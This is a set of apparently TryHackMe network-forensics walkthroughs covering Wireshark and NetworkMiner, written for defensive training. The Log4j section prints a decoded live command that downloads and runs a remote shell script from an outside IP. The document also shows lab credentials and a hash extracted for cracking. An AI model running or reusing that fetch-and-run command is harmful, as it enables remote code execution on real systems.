In this exercise, network topology and HTTP session details were analyzed to trace file downloads from external endpoints.

#### Network Topology Setup
![Network Topology - Scenario 1]<img width="666" height="646" alt="1 1" src="https://github.com/user-attachments/assets/c228d137-10c7-445d-a42a-5dbeefaf37b0" />

#### HTTP Packet Details
* **Source IP:** `203.0.113.200`
* **Destination IP:** `192.168.0.3`
* **Requested File / Attachment:** `install.ps1`
* **HTTP Status Code:** `200 OK`

![HTTP Packet Details]<img width="669" height="647" alt="1 2" src="https://github.com/user-attachments/assets/7650476b-75f1-4324-b9a0-fc0651a91d85" />

---

### Scenario 2: DNS Infiltration Investigation

A workstation on the network was compromised, and malicious Command and Control (C2) instructions were transmitted via DNS TXT records.

#### Identifying the Optimal Tap Placement
To capture all DNS traffic efficiently, the network tap must be placed directly in front of the primary DNS server (`SRV-DNS`), as all external host DNS queries and replies route through this point.

![DNS Infiltration Challenge Interface](<img width="671" height="645" alt="2 1" src="https://github.com/user-attachments/assets/a5e69485-aee9-4957-a1ea-79e2ae7edecf" />
![Network Topology Map]<img width="670" height="645" alt="2 2" src="https://github.com/user-attachments/assets/b0b4dbf2-2f68-4603-91c8-009c532df0af" />
![Correct TAP Placement on SRV-DNS]<img width="667" height="647" alt="2 3" src="https://github.com/user-attachments/assets/ee5852d6-6dd6-43aa-be83-af730826f050" />

#### DNS Packet Stream Analysis
Once the TAP was configured, DNS traffic streams were inspected for high-entropy or unexpected TXT record queries.

![Captured DNS Packet Log]<img width="675" height="647" alt="2 4" src="https://github.com/user-attachments/assets/62c71e2c-e856-4479-8ee5-f8a3cf9962fe" />

#### Extracting the Flag from DNS TXT Record
* **Queried Domain:** `c2.tryhackme.thn`
* **Query Type:** `TXT/IN`

![DNS TXT Response Payload]<img width="662" height="407" alt="2 5" src="https://github.com/user-attachments/assets/10ca588e-191b-429b-8e59-d5a5765a7c64" />

---

## 🎉 Room Completion

![Room Completion Badge]<img width="1365" height="645" alt="3" src="https://github.com/user-attachments/assets/2fe480c8-df87-43d3-acd1-5d4ab91be930" />




# TryHackMe: Wireshark: The Basics Walkthrough

In this room, I walked through the fundamentals of Wireshark, learning how to inspect packet captures, extract hidden files, follow HTTP streams, and analyze network warnings. Here is how I tackled each part of the room step-by-step!

---

## Task 1: Getting Started & Examining Capture File Properties

I started off by booting up the target environment and opening the main capture file, `Exercise.pcapng`, inside Wireshark. 

![Wireshark Startup Interface]<img width="681" height="645" alt="1 1" src="https://github.com/user-attachments/assets/78a31203-4422-4d60-b99c-96c5ea60ad32" />

Before diving into individual packets, I wanted to see what high-level metadata was hidden in the file. I navigated to **Statistics -> Capture File Properties**. Inside the file properties window, I spotted a custom file comment left by the author that contained our first flag:

* **Capture File Comment Flag:** `TryHackMe_Wireshark_Demo`

![Capture File Properties & Flag]<img width="674" height="641" alt="1 2" src="https://github.com/user-attachments/assets/c79049c3-9099-4878-95f9-e5587cf591d7" />

I also spent some time checking the general packet list display to get familiar with frame structures and protocols.

![Packet List Display]<img width="681" height="646" alt="1 3" src="https://github.com/user-attachments/assets/14f158b7-3cbb-4a3b-be7a-8c791d852134" />

While I was still in the properties menu, I also checked the cryptographic hashes generated for the capture file itself. I located the SHA256 hash string for verification:

* **SHA256 Hash:** `f446de335565fb0b0ee5e5a3266703c778b2f3dfad7efaeccb2da5641a6d6eb`

![SHA256 Hash Details]<img width="676" height="645" alt="1 4" src="https://github.com/user-attachments/assets/f5c9355f-ac94-4374-8414-10a753625b68" />

---

## Task 2: Packet Details & Layer Analysis

Next, I moved on to analyzing individual frame details and TCP reassembly streams.

![HTTP & XML Payload Analysis]<img width="683" height="646" alt="2 1" src="https://github.com/user-attachments/assets/cf7b121b-0daf-4fc2-92bc-3180bd78a10d" />

I inspected the frame timing headers to find the exact packet arrival timestamp down to the microsecond:

* **Arrival Time:** `May 13, 2004 10:17:12.158193000 UTC`

![Arrival Time Header]<img width="666" height="441" alt="2 2" src="https://github.com/user-attachments/assets/258f0d42-76fc-4e03-87c8-36979cd59605" />

Looking into the IP header details for Packet 38, I checked the IP fields to find the Time to Live (TTL) value:

* **Time to Live (TTL):** `47`

![IP Header TTL Detail]<img width="673" height="448" alt="2 3" src="https://github.com/user-attachments/assets/1fb077db-4f1e-4131-a752-ead589322fc2" />

![IP Header TTL Field Highlighted]<img width="679" height="620" alt="2 4" src="https://github.com/user-attachments/assets/091b4fc1-7051-47b4-8c84-56f6a0bdf49e" />

I also observed how Wireshark reassembles multi-segment TCP payloads into unified application streams.

![Reassembled TCP Payload]<img width="674" height="457" alt="2 5" src="https://github.com/user-attachments/assets/11af64b9-fe69-4159-ad67-d2e326853c7a" />

---

## Task 3: HTTP Stream Analysis, File Extraction & Expert Info

Things started getting interesting here! I began looking into HTTP traffic to see what files were being transferred over the network. First, I examined the HTTP response headers to extract status codes and ETag tags.

* **HTTP Response Code:** `200 OK`
* **ETag Value:** `"9a01a-4696-7e354b00"`

![HTTP Response Header and ETag]<img width="678" height="645" alt="3 1" src="https://github.com/user-attachments/assets/a8497968-ca5d-4f58-9b51-f6f1f8de681e" />

When inspecting Packet 12, I checked the packet comments and found a repeating string designed as a red herring.

![Packet Comment Window]<img width="674" height="641" alt="3 2" src="https://github.com/user-attachments/assets/ce91bd86-7ca9-4e01-9c4f-41fe4e29f6e8" />

I exported the image payload (`image.jpg`) to my local environment and verified its integrity using terminal tools by running `md5sum image.jpg`:

* **MD5 Hash Result:** `11cd574a42865a956ccde2d04495ebf`

![Terminal MD5 Calculation]<img width="674" height="643" alt="3 3" src="https://github.com/user-attachments/assets/4a7d7c43-040f-418d-85ce-aefd49b6d73e" />

Next, I wanted to extract hidden files transferred over HTTP. I went to **File -> Export Objects -> HTTP**, filtered for `.txt` files, and located an exported document (`note.txt`).

![HTTP Object List Window]<img width="671" height="548" alt="3 4" src="https://github.com/user-attachments/assets/736806d3-84b5-4e8d-ab33-fa6b62786647" />

Opening the extracted file revealed ASCII banner art indicating the alien name:

* **Alien Name:** `PACKETMASTER`

![Extracted note.txt ASCII Banner]<img width="670" height="644" alt="3 5" src="https://github.com/user-attachments/assets/2c9d2be9-a752-4daa-98bf-2d9c8e5f466b" />

To wrap up Task 3, I opened Wireshark's built-in diagnostic tool via **Analyze -> Expert Information** to view protocol warnings and errors logged during the capture.

* **HTTP Warnings Count:** `1636`

![Wireshark Expert Info Window]<img width="679" height="646" alt="3 6" src="https://github.com/user-attachments/assets/ea85d673-3c01-4d03-96cf-db9e27abba11" />

---

## Task 4: Filtering Traffic & Following Streams

For the final task, I focused on filtering down the capture file using Wireshark display filters. I applied the filter `http` to isolate Web application requests.

![Filtered HTTP Traffic]<img width="678" height="646" alt="4 1" src="https://github.com/user-attachments/assets/2a49c9da-5950-4af7-80f1-dbe508b489dd" />

Finally, I inspected full session streams by right-clicking and selecting **Follow -> HTTP Stream** (`tcp.stream eq 12`). Reading through the raw HTTP session allowed me to find query parameters (`artist=2`) and identify the second artist's name:

* **Artist Name:** `Blad3`

![Following HTTP Stream 12]<img width="681" height="645" alt="4 2" src="https://github.com/user-attachments/assets/e590ad47-e5a3-4f75-ad82-ce8c8dfd82ad" />

---

## 🎉 Room Completion

After submitting the final flag, I officially finished all tasks and completed the room!

![TryHackMe Room Completed]<img width="1365" height="644" alt="5" src="https://github.com/user-attachments/assets/eedce4bd-b9aa-41b2-876b-27654124691a" />




# TryHackMe: Wireshark: Packet Operations Walkthrough

In this room, I explored Wireshark's statistics tools, endpoint details, packet operations, and advanced display filters—focusing on analyzing resolved addresses, conversation tables, IP locations, load distribution, and target display filters. Here is how I completed each section step-by-step!

---

## Task 1: Address Resolution & Endpoint Analysis

I started off by examining resolved hostnames in Wireshark under **Statistics -> Resolved Addresses**. 

![Resolved Hostnames Window]<img width="677" height="610" alt="1 1" src="https://github.com/user-attachments/assets/0254f93e-caf3-4a5d-9e1c-776f33ee3ce9" />

* **Resolved Hostname:** `bbc.map.fastly.net` mapped to `199.232.24.81`

Next, I opened the **Conversations** window to analyze IPv4 traffic statistics.

![IPv4 Conversations Table]<img width="669" height="451" alt="1 2" src="https://github.com/user-attachments/assets/0513f4d3-ebfd-464e-87c4-4920e3eca704" />

I then inspected network statistics in the **Endpoints** window, reviewing MAC addresses and transferred packet volumes.

![Ethernet Endpoints Details]<img width="675" height="644" alt="1 3" src="https://github.com/user-attachments/assets/063dcd61-f874-44cd-ab8a-aad1710fb9d2" />

Navigating through IPv4 Endpoints revealed geographic information attached to target IP addresses.

![IPv4 Endpoint Locations]<img width="668" height="459" alt="1 4" src="https://github.com/user-attachments/assets/8f619952-89ff-4663-91bb-760a9c47f43d" />

Scrolling down the list displayed Autonomous System (AS) Organizations linked to the traffic.

![AS Organization Details]<img width="669" height="455" alt="1 5(2)" src="https://github.com/user-attachments/assets/6fa09493-d035-4b05-92d1-b2692361d1b4" />

I also checked specific endpoint IP entries and packet distribution statistics across sessions.

![IPv4 Endpoint Statistics]<img width="667" height="424" alt="1 5" src="https://github.com/user-attachments/assets/22529431-6162-4d07-a839-0e3606f5d6d1" />

---

## Task 2: Protocol Statistics & Traffic Distribution

Moving into Task 2, I opened the **Destinations and Ports** window to inspect top destination IPs and their port usage percentages.

![Destinations and Ports Statistics]<img width="672" height="504" alt="2 1" src="https://github.com/user-attachments/assets/4b26265d-fa13-49eb-8a64-473a4c8f3cd9" />


* **Top Destination IP:** `10.100.1.33` (accounting for 36.09% of traffic)

Next, I analyzed DNS service statistics to measure request-response performance.

![DNS Service Stats]<img width="657" height="449" alt="2 2" src="https://github.com/user-attachments/assets/93b9be91-6c0d-482f-a838-5f81c05407ad" />

* **Average Request-Response Time:** `0.07` seconds

I also checked traffic distribution details across DNS query types and service responses.

![DNS Query & Response Analysis]<img width="664" height="482" alt="2 3" src="https://github.com/user-attachments/assets/9ccfe73c-4901-4837-bee5-299825368e11" />

---

## Task 3: Load Distribution & Display Filtering Basics

In Task 3, I navigated to **Statistics -> Load Distribution** to analyze domain traffic distribution.

![Load Distribution Window]<img width="670" height="596" alt="3 1" src="https://github.com/user-attachments/assets/9968d2d7-8fc1-432e-ab62-cdf4a3a3c96c" />

* **Rad MSN Domain Count:** `39` packets routed to `rad.msn.com`

Next, I filtered network traffic by Time-To-Live using the display filter `ip.ttl < 10` to isolate low-TTL packets.

![Filter ip.ttl < 10]<img width="701" height="578" alt="3 2" src="https://github.com/user-attachments/assets/ee155489-0ba6-435f-a91a-89bd3f45b088" />

* **Total Packets Displayed:** `66`

I then filtered for target TCP port traffic using `tcp.port==4444`.

![Filter tcp.port==4444]<img width="667" height="584" alt="3 3" src="https://github.com/user-attachments/assets/b4ea7e0d-142e-46b8-a1d0-da376f24a636" />

* **Total Packets Displayed:** `63`

Following that, I combined HTTP method filters with port criteria using `http.request.method==GET && tcp.port==80`.

![Filter HTTP GET on Port 80]<img width="668" height="582" alt="3 4" src="https://github.com/user-attachments/assets/61dc77a8-97ee-4800-befb-80e6a92b5223" />

* **Total Packets Displayed:** `52`

Finally, I filtered for DNS A record queries using `dns.a`.

![Filter dns.a]<img width="670" height="578" alt="3 5" src="https://github.com/user-attachments/assets/5928e400-e3ee-4278-bb43-c548728c18e8" />

* **Total Packets Displayed:** `50`

---

## Task 4: Advanced Display Filters

In Task 4, I practiced crafting complex logical and string matching filters. First, I targeted non-standard HTTP traffic using `http.server contains IIS && !tcp.port==80`.

![Filter IIS Server Not Port 80]<img width="670" height="591" alt="4 1" src="https://github.com/user-attachments/assets/0b26ed62-1485-4dab-bf8c-95ffa3032f59" />

* **Total Packets Displayed:** `21`

Next, I isolated specific web server responses using exact string matching with `http.server == "Microsoft-IIS/7.5"`.

![Filter Microsoft-IIS/7.5 Server]<img width="669" height="582" alt="4 2" src="https://github.com/user-attachments/assets/87be6dee-26e3-42ca-a42d-e2a1679269d0" />

* **Total Packets Displayed:** `75`

I then executed set member queries across multiple TCP ports using `tcp.port in {3333 4444 9999}`.

![Filter tcp.port Set Membership]<img width="669" height="591" alt="4 3" src="https://github.com/user-attachments/assets/eb92aef8-75cc-4948-a61c-edc7a9c737e6" />

* **Total Packets Displayed:** `223`

Using regular expressions with string conversion, I filtered for even TTL values via `string(ip.ttl) matches "[02468]$"`.

![Filter Regular Expression TTL Matches]<img width="670" height="580" alt="4 4" src="https://github.com/user-attachments/assets/1dd62f52-51d0-49b8-b54c-eec21632d3b8" />

* **Total Packets Displayed:** `77289`

Next, I analyzed invalid or uncalculated TCP checksums using `tcp.checksum.status==0`.

![Filter TCP Checksum Status 0]<img width="670" height="587" alt="4 5" src="https://github.com/user-attachments/assets/3a21a4e7-c2fa-4144-b4e1-509016e57b50" />

* **Total Packets Displayed:** `34185`

Finally, I retrieved successful HTTP image downloads matching specific MIME types using `(http.response.code == 200 ) && (http.content_type matches "image(gif|jpeg)")`.

![Filter Successful Image Content Responses]<img width="668" height="586" alt="4 6" src="https://github.com/user-attachments/assets/155439f7-b9ee-4e6a-ba7c-809aabf02e84" />

* **Total Packets Displayed:** `261`

---

## 🎉 Room Completion

![Room Completion Badge]<img width="1365" height="644" alt="5" src="https://github.com/user-attachments/assets/4dfd487f-2ff3-4422-afca-23c8950b9eae" />

* **User:** kaviboy
* **Status:** Room completed!
* **Focus Area:** Wireshark Packet Operations, Statistics, & Advanced Display Filtering




# TryHackMe: Wireshark: Display Filters Walkthrough

In this lab, I used Wireshark display filters to analyze network traffic, inspect protocols, extract credentials, detect tunneling and exfiltration, decode exploit payloads, decrypt TLS/HTTP2 traffic, and analyze firewall ACL rules across Tasks 1 through 8.

---

## Task 1: Basic Display Filter Syntax & TCP Options

I started Task 1 by isolating TCP SYN packets with zero ACK flags and a specific window size using `tcp.flags.syn==1 and tcp.flags.ack==0 and tcp.window_size > 1024`.

![Filter TCP SYN Packets]<img width="669" height="581" alt="1 1" src="https://github.com/user-attachments/assets/b5ee065d-cc96-4244-b61c-5bc6bc85cf8a" />

* **Total Packets Displayed:** `1000` (15.3%)

Next, I narrowed down communication between two IP addresses on specific ports using `(ip.addr eq 10.106.60.7 and ip.addr eq 10.10.47.123) and (tcp.port eq 42026 and tcp.port eq 80)`.

![Filter Specific IP and Port Traffic]<img width="668" height="589" alt="1 2" src="https://github.com/user-attachments/assets/eefd84b1-4867-49ed-ac29-1596eb19e482" />

* **Total Packets Displayed:** `4` (0.1%)

I then filtered for ICMP Destination Unreachable messages using `icmp.type==3 and icmp.code==3`.

![Filter ICMP Destination Unreachable]<img width="671" height="591" alt="1 3" src="https://github.com/user-attachments/assets/32a06554-e1c4-4c81-9b91-1377fe2ab465" />

* **Total Packets Displayed:** `1083` (16.5%)

Finally, I targeted UDP traffic within a specific port range using `udp.port in {55..70}`.

![Filter UDP Port Range]<img width="668" height="581" alt="1 4" src="https://github.com/user-attachments/assets/91408e2a-a5c9-41d5-b953-dbb269c9d6ca" />

* **Total Packets Displayed:** `12` (0.2%)

---

## Task 2: Network Traffic & Credential Inspection

Moving into Task 2, I examined ARP broadcast traffic originated by a specific IPv4 source using `arp.src.proto_ipv4 == 192.168.1.25`.

![Filter ARP Traffic by Source IP]<img width="669" height="584" alt="2 1" src="https://github.com/user-attachments/assets/f5b11595-01d6-4c5e-919d-1758808af69e" />

* **Total Packets Displayed:** `284` (9.9%)

Next, I filtered HTTP traffic associated with a specific MAC address using `eth.addr == 00:0c:29:e2:18:b4 and http`.

![Filter HTTP Traffic by MAC Address]<img width="668" height="582" alt="2 2" src="https://github.com/user-attachments/assets/0a6e4ece-39ce-4a82-88bf-c822b2b92a3a" />

* **Total Packets Displayed:** `90` (3.1%)

To locate credential submissions, I searched for HTTP requests containing form password fields via `eth.addr == 00:0c:29:e2:18:b4 and http and urlencoded-form.key==pass`.

![Filter Password Key Submissions]<img width="669" height="587" alt="2 3" src="https://github.com/user-attachments/assets/0d9f5c9c-4d87-48ad-8d5a-900561539b7c" />

* **Total Packets Displayed:** `6` (0.2%)

Inspecting packet #1668 revealed submitted credentials in plain text.

![Inspect Packet 1668 Plaintext Password]<img width="675" height="584" alt="2 4" src="https://github.com/user-attachments/assets/4513ab3d-490a-4185-8c4c-e582f543e761" />

* **Extracted Password:** `clientnothere!`

Finally, I searched form submission comments across HTTP packets to locate cleartext feedback values.

![Extract Form Submission Feedback]<img width="672" height="584" alt="2 5" src="https://github.com/user-attachments/assets/d189bfab-9c70-4abe-a0c9-acebf0f7dab0" />

* **Form Comment Value:** `Nice work!`

---

## Task 3: Protocol Specific Analysis (DHCP & Kerberos)

In Task 3, I inspected DHCP requests containing hostnames matching a target string using `dhcp.option.hostname contains "A30"`.

![Filter DHCP Hostname Option]<img width="670" height="590" alt="3 1" src="https://github.com/user-attachments/assets/5cabca31-49a2-47ed-a651-030f9204aa1c" />

* **Client MAC Address:** `9a:81:41:cb:96:6c`

Next, I filtered NetBIOS Name Service (NBNS) packets by name and opcode using `nbns.name contains "LIVALJM" && nbns.flags.opcode==5`.

![Filter NBNS Packets]<img width="670" height="587" alt="3 2" src="https://github.com/user-attachments/assets/54e157cf-8414-4ae4-9003-32a38f81f063" />

* **Total Packets Displayed:** `16` (0.0%)

I then filtered DHCP requests targeting a specific requested IP address using `dhcp.option.requested_ip_address==172.16.13.85`.

![Filter Requested IP Address]<img width="669" height="584" alt="3 3" src="https://github.com/user-attachments/assets/e978283d-a629-442b-9347-41beaba182f1" />

* **Host Name Identified:** `Galaxy-A12`

Navigating to `kerberos.pcap`, I filtered Kerberos traffic containing principal string patterns via `kerberos.CNameString contains "u5"`.

![Filter Kerberos CNameString u5]<img width="668" height="584" alt="3 4" src="https://github.com/user-attachments/assets/45236b8f-707d-4fdc-8531-0560ca188486" />

* **Source IP:** `10.1.12.2`

I used CyberChef to defang the extracted IP address for safe documentation.

![Defang Source IP in CyberChef]<img width="1365" height="644" alt="3 5" src="https://github.com/user-attachments/assets/e247faa5-9951-4bd7-ae04-796bd7021d52" />

* **Defanged IP:** `10[.]1[.]12[.]2`

Finally, I filtered Kerberos TGS requests containing machine account signatures using `kerberos.CNameString contains "$"`.

![Filter Kerberos Machine Accounts]<img width="669" height="584" alt="3 6" src="https://github.com/user-attachments/assets/be6e8850-267d-41a9-848e-94404ad1e3c2" />

* **CNameString Extracted:** `xp1$`

---

## Task 4: Tunneling & Exfiltration Detection

In Task 4, I analyzed payload sizes in ICMP traffic to detect ICMP tunneling using `data.len>64 and icmp`.

![Filter ICMP Tunneling Traffic]<img width="669" height="562" alt="4 1" src="https://github.com/user-attachments/assets/fcbc1313-8153-480e-b73c-63cecb3424a6" />

Next, I searched for long DNS queries associated with DNS exfiltration using `dns.qry.name.len>15 and !mdns`.

![Filter DNS Exfiltration Queries]<img width="671" height="591" alt="4 2" src="https://github.com/user-attachments/assets/ed965da9-6072-4002-b72f-aa560ab6e3d4" />

I extracted the exfiltrated hostname payload from the packet details window.

![Extract Exfiltrated Hostname Payload]<img width="674" height="490" alt="4 3" src="https://github.com/user-attachments/assets/36598126-81b1-4bdd-a316-0efda25e103a" />

* **Extracted Domain:** `dataexfil.com`

Using CyberChef, I defanged the exfiltrated domain.

![Defang Domain in CyberChef]<img width="1365" height="644" alt="4 4" src="https://github.com/user-attachments/assets/67eaf4b6-e67e-4014-9b60-5ff0d1a80e15" />

* **Defanged Domain:** `dataexfil[.]com`

---

## Task 5: FTP Traffic & Stream Analysis

In Task 5, I analyzed FTP login failure response codes using `ftp.response.code==530`.

![Filter FTP Response Code 530]<img width="674" height="588" alt="5 1" src="https://github.com/user-attachments/assets/3a8851ee-427a-4f62-b707-7564124e2f7c" />

* **FTP Response Message:** `530 Login incorrect.`

Next, I filtered for FTP response code 213 using `ftp.response.code==213`.

![Filter FTP Response Code 213]<img width="672" height="582" alt="5 2" src="https://github.com/user-attachments/assets/c99bcd43-53dc-44c2-822f-886350b2ef1c" />

* **Response Argument (File Size in Bytes):** `39424`

Following the TCP stream for `tcp.stream eq 714`, I inspected the command sequence to find the target file being requested.

![Follow TCP Stream - File Request]<img width="670" height="587" alt="5 3" src="https://github.com/user-attachments/assets/920da71c-8ade-4b1b-ba2a-e959bc13c31a" />

* **File Name Requested:** `resume.doc`

Continuing down stream 714, I identified a failed site command execution.

![Follow TCP Stream - Site Command Failure]<img width="671" height="585" alt="5 4" src="https://github.com/user-attachments/assets/8abf335c-3521-4821-9a4f-e695781486e2" />

* **Failed Command:** `SITE CHMOD 777`

---

## Task 6: HTTP User-Agent Analysis & Exploit Payload Decoding

In Task 6, I filtered all HTTP User-Agents using `http.user_agent`.

![Filter User-Agents Overview]<img width="670" height="588" alt="6 1" src="https://github.com/user-attachments/assets/a345ad52-5c73-4291-9b18-02f492e88090" />

* **Target Host Name:** `i7.photobucket.com`

Scanning the results for anomalies, I spotted a typo in a User-Agent string.

![Detect Typo in User-Agent]<img width="670" height="590" alt="6 2" src="https://github.com/user-attachments/assets/bbdfdbc3-7d37-4028-9fcf-4a6d926d703d" />

* **Misspelled User-Agent String:** `Mozlila/5.0 (X11; Ubuntu; Linux x86_64; rv:100.0) Gecko/20100101 Firefox/100.0`

Next, I filtered for Log4j injection attempts using `(ip contains "jndi") or (ip contains "Exploit")`.

![Filter Log4j Exploit Packets]<img width="670" height="588" alt="6 3" src="https://github.com/user-attachments/assets/0e5f9e6a-0b13-4876-ba4d-64040cc2871d" />

Inspecting packet #444 revealed a JNDI LDAP string containing a Base64 payload in the User-Agent header.

![Inspect Base64 Exploit Payload]<img width="664" height="577" alt="6 4" src="https://github.com/user-attachments/assets/8a04b6c1-05ff-4c15-8a52-9fb68f635af4" />

* **Encoded Payload:** `d2dldCBodHRwOi8vNjIuMjEwLjEzMC4yNTAvMWguc2g7Y2htb2QgK3ggMWguc2g7Li8xaC5zaA==`

I pasted the encoded payload into CyberChef to decode the Base64 string and defang the IP address.

![Decode Base64 and Defang IP in CyberChef]<img width="1365" height="645" alt="6 5" src="https://github.com/user-attachments/assets/cc3cc473-0c1b-4fa5-8c64-13686cb4455a" />

* **Decoded Command:** `wget http://62.210.130.250/1h.sh;chmod +x 1h.sh;./1h.sh`
* **Defanged Command Output:** `wget http://62[.]210[.]130[.]250/1h.sh;chmod +x 1h.sh;./1h.sh`

---

## Task 7: Web Traffic, TLS SNI & Decryption

In Task 7, I isolated HTTP requests and TLS Client Hello messages while filtering out noise using `(http.request or tls.handshake.type==1) and !(ssdp)`.

![Filter TLS Handshakes - Frame 13]<img width="668" height="586" alt="7 1" src="https://github.com/user-attachments/assets/2f318424-4575-4ab8-8cbb-54283da7a821" />

* **Server Name (Frame 13):** `clientservices.googleapis.com`

Inspecting frame #16 revealed a second Google domain in the Server Name Indication extension.

![Filter TLS Handshakes - Frame 16]<img width="673" height="591" alt="7 2" src="https://github.com/user-attachments/assets/a33516a4-6272-4565-9d37-984d2355f877" />

* **Server Name (Frame 16):** `accounts.google.com`

To inspect encrypted HTTP/2 traffic, I imported the master secret key file (`KeysLogFile.txt`) under Wireshark's **Preferences -> Protocols -> TLS** menu.

![Load TLS KeysLogFile]<img width="673" height="583" alt="7 3" src="https://github.com/user-attachments/assets/41262e24-98b3-46ac-b039-85c31ccea24f" />

Applying the `http2` display filter allowed me to view the decrypted HTTP/2 streams across packets.

![Filter Decrypted HTTP/2 Traffic]<img width="670" height="584" alt="7 4" src="https://github.com/user-attachments/assets/47e1a407-ec1d-4a15-bf3b-595b9431730e" />

I located Packet #322, which contained an HTTP/2 GET request for a Google Safe Browsing authority endpoint.

![Inspect Decrypted TLS Header]<img width="672" height="584" alt="7 5" src="https://github.com/user-attachments/assets/fd37e534-ed49-43df-914d-428281db80bb" />

* **Decrypted Target Domain:** `safebrowsing.googleapis.com`

I defanged the target domain using CyberChef for safe reporting.

![Defang Domain in CyberChef]<img width="1365" height="645" alt="7 6" src="https://github.com/user-attachments/assets/1f2c3687-9e45-4e29-a85f-413259f1f71d" />

* **Defanged Domain:** `safebrowsing[.]googleapis[.]com`

Searching packet bytes for `flag.txt` brought me to an HTTP/2 HEADERS stream containing the requested path `/f6l4ta5w6gidsga3/flag.txt`.

![Search Flag Text Stream]<img width="838" height="592" alt="7 7" src="https://github.com/user-attachments/assets/5b90a337-c533-423c-b57e-1622793000fa" />

I exported the HTTP object from `situla.bitbit.net` via **File -> Export Objects -> HTTP**.

![Export HTTP Objects]<img width="839" height="562" alt="7 8" src="https://github.com/user-attachments/assets/ca03ccec-596c-40e5-bb9b-ef396a00b19c" />

Opening the exported text file revealed ASCII art surrounding the flag value.

![Read Flag Text File]<img width="840" height="517" alt="7 9" src="https://github.com/user-attachments/assets/39ce40fe-2d47-4e14-8abc-709d1e64e3ad" />

* **Extracted Flag:** `FLAG{THM-PACKETMASTER}`

---

## Task 8: Bonus Exercises & Credential Hunting

In the bonus capture file, I navigated to **Tools -> Credentials** to inspect all automatically detected cleartext authentication pairs.

![Inspect Credentials Window]<img width="839" height="586" alt="8 1" src="https://github.com/user-attachments/assets/487e17cb-4348-4e43-b93c-ec1d3a486f6a" />

* **Discovered HTTP Username:** `afiiskc`
* **Extracted HTTP Credentials:** `afiiskc:akkc`

Following the TCP stream for stream 22 (`tcp.stream eq 22`) allowed me to review the raw FTP authentication attempt.

![Follow TCP Stream 22]<img width="844" height="612" alt="8 2" src="https://github.com/user-attachments/assets/5252d36c-e05e-4ded-87c3-7721bc1809ae" />

* **FTP Username Attempt:** `administrator`
* **FTP Authentication Status:** `530 Login incorrect.`

Next, I generated IPFirewall (ipfw) ACL rules for packet #99 via **Analyze -> Firewall ACL Rules**.

![Generate Firewall ACL Rules - Deny Rules]<img width="840" height="596" alt="9 1" src="https://github.com/user-attachments/assets/9e4a7378-30a0-42e3-afc4-9f5d61e3c20e" />

* **Generated Deny Rule (Source IP):** `add deny ip from 10.121.70.151 to any in`
* **Generated Deny Rule (Destination IP):** `add deny ip from 10.234.125.254 to any in`

Finally, I evaluated packet #231 to generate permissive IPFirewall ACL rules for MAC and port filters.

![Generate Firewall ACL Rules - Allow Rules]<img width="842" height="591" alt="9 2" src="https://github.com/user-attachments/assets/0f57f81d-9fab-43a6-85c9-afcb9eae79ab" />

* **Generated Allow Rule (Destination MAC):** `add allow MAC 00:d0:59:aa:af:80 any in`

---

## 🎉 Room Completion

![Room Completed Banner]<img width="1365" height="647" alt="10" src="https://github.com/user-attachments/assets/aa0f8eb4-7d3e-476c-b914-a220da34e9b3" />

* **Status:** Completed
* **Focus Area:** Wireshark Advanced Filters, Protocol Analysis, FTP Stream Analysis, Log4j Payload Decoding, TLS Decryption (HTTP/2), Object Exporting, Firewall ACL Rule Generation, & Credential Extraction




# 🔬 NetworkMiner Forensic Analysis & CTF Walkthrough

## 📌 Project Overview
This repository contains a comprehensive step-by-step network forensics writeup and packet analysis using **NetworkMiner 2.7.2**. The investigation covers parsing raw packet captures (`.pcap`), mapping active network hosts, reconstructing transmitted files and images, capturing cleartext credentials, extracting authentication hashes, and inspecting anomalous network traffic.

### 🛠️ Tools & Technologies Used
* **Primary Tool:** NetworkMiner 2.7.2 (Network Forensic Analysis Tool - NFAT)
* **Protocols Analyzed:** HTTP, POP3, IMAP, DNS, NTLMSSP, TLS, TCP/IP
* **Key Artifacts Extracted:** Plaintext passwords, NetNTLMv2 hashes, web payloads, reconstructed images, and email communications

---

## Part 1: Host Discovery & Basic Packet Analysis

### Host Enumeration
Loaded the capture file into NetworkMiner and sorted the host list by IP address in ascending order to map all active network endpoints.
![Host Enumeration]<img width="673" height="581" alt="1 1" src="https://github.com/user-attachments/assets/06dfc109-5958-4c77-9635-6c179e4644cb" />

### PCAP Metadata Verification
Opened the Metadata window for `mx-3.pcap` to verify the frame count (460 frames), overall capture timeframe, and the MD5 hash checksum (`bb1df7cb425b1e0c2c83171a45787e16`).
![PCAP Metadata Verification]<img width="672" height="582" alt="1 2" src="https://github.com/user-attachments/assets/66f62b07-a5c1-4b5a-aafc-1300aa68d637" />

### MAC Address Identification
Inspected host `145.253.2.203` to identify its MAC address (`FEFF20000100`) and noted shared physical address usage across multiple IP endpoints.
![MAC Address Identification]<img width="674" height="574" alt="1 3" src="https://github.com/user-attachments/assets/89205e16-2990-42f7-a1d9-2f81d61738ae" />

### Traffic Statistics Analysis
Analyzed data transfer metrics for `65.208.228.223` (`www.ethereal.com`), recording an outgoing traffic total of 72 sent packets (76,368 bytes).
![Traffic Statistics Analysis]<img width="677" height="583" alt="1 4" src="https://github.com/user-attachments/assets/d2f485e6-69d8-4587-9ee3-00acf3d54efa" />

### Server Banner Grabbing
Expanded Host Details for `65.208.228.223` to identify the web server software banner operating on TCP port 80 (Apache).
![Server Banner Grabbing]<img width="680" height="589" alt="1 5" src="https://github.com/user-attachments/assets/c1699cc4-c7b3-4ec3-92d9-b67bf94a2723" />

### NTLMSSP Authentication Capture
Switched to the Credentials tab to capture active NTLMSSP authentication traffic between client `172.16.66.37` and server `172.16.66.36` for user `#B\Administrator`.
![NTLMSSP Authentication Capture]<img width="680" height="585" alt="1 6" src="https://github.com/user-attachments/assets/a93319fa-715c-41be-be45-52cd4981fc68" />

### NetNTLMv2 Hash Extraction
Scrolled horizontally on the Credentials tab to extract the raw NetNTLMv2 response hash for offline password cracking attempt.
![NetNTLMv2 Hash Extraction]<img width="676" height="580" alt="1 7" src="https://github.com/user-attachments/assets/f4e13e3a-2036-4dbe-a29e-2d9ea130f328" />

---

## Part 2: File Reconstruction, Anomalies & Message Inspection

### Text File Analysis
Opened the details for extracted file `index.EE08FE3A[1].txt` and inspected the hex content to reveal references to CentOS mirror repository paths.
![Text File Analysis]<img width="675" height="578" alt="2 1" src="https://github.com/user-attachments/assets/c978dd2f-a1bd-4374-8943-847a6a03c9e8" />

### HTML Artifact Hex Decoding
Analyzed `index[1].html` and converted hex string `6C616E64657273` into cleartext ASCII to recover the name Ned Flanders.
